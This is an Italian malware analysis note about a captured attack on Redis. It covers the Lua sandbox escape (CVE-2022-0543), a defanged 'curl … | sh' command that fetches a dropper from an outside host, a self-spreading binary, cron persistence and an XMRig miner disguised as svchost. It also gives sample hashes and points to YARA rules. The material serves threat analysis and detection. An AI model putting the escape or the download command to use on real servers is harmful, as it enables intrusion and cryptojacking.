# 28 — Redis `EVAL` (CVE-2022-0543) → `sh` → spreader `e1` e miner `miad64`

Catturato il 2026-12-11 dall'origine `118.25.20[.]114`. I binari non sono nel repository.

## Catena
1. `EVAL` con `package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0','luaopen_io')` e `io.popen`: è la fuga dalla sandbox Lua dei pacchetti Debian/Ubuntu (CVE-2022-0543).
2. `curl -fsSL hxxp://45.146.91[.]110/s03/sh | sh`.
3. Lo script sceglie per architettura `e1`..`e4` (da `/s03`) e `miad64`/`miad32`/`miar64`/`miar32` (da `/m02`).
4. Scarica con curl, wget, busybox, perl, python e, come ultima riserva, `scp` verso `45.146.91[.]110:56722` (utente `dlr`) con una chiave privata ed25519 incorporata (commento `scp-download-only`). **La chiave è omessa** nella copia pubblicata e non è stata usata.
5. Persistenza cron `*/30` per il miner; lo script si cancella.

## `e1` (ELF x86-64 statico)
Parla il protocollo Redis (RESP) e invia lo stesso `EVAL`; scrive in `/var/spool/cron/crontabs` e usa `hxxp://45.146.91[.]110/s03/sh`. È il propagatore. Estratto decompilato con Ghidra.

## `miad64` (ELF x86-64, UPX NRV2E)
Decompresso con un decompressore scritto per l'occasione (i blocchi, senza inversione del filtro sulle chiamate: adatto alle stringhe, non eseguibile). Le stringhe (`donate-level`, `stratum+tcp://`) indicano XMRig; vedi la sezione sulla configurazione.

## Configurazione di `miad64`
XMRig compilato con configurazione predefinita `{"pools":[]}`, file `config.json` o `.config/svchost.json` (si presenta come "Windows Service Host") e l'indirizzo `45.146.91[.]110` incorporato accanto alle opzioni `daemon`. Pool e wallet non compaiono in chiaro né con XOR a un byte.

## Campioni
| File | Byte | SHA-256 |
|---|---:|---|
| `redis_miad64` | 3264712 | `34a21716a27ec9444b63d7885dd5ce99c1dcf856c2e612c0793507a9af732cc1` |
| `redis_sh` | 2102 | `4c6af2831abf9a9cfe33b047b97ae59eaf6455b83bbfa935622cf50ea4613c37` |
| `redis_e1` | 823944 | `be6e1b6c5354d3118eede007eb2b5e5240b8ac908275867e2846d5bd472116dd` |

## Rilevamento
Regole YARA in `yara/redis_lua_miner.yar`; IOC in `ioc_feeds/`.
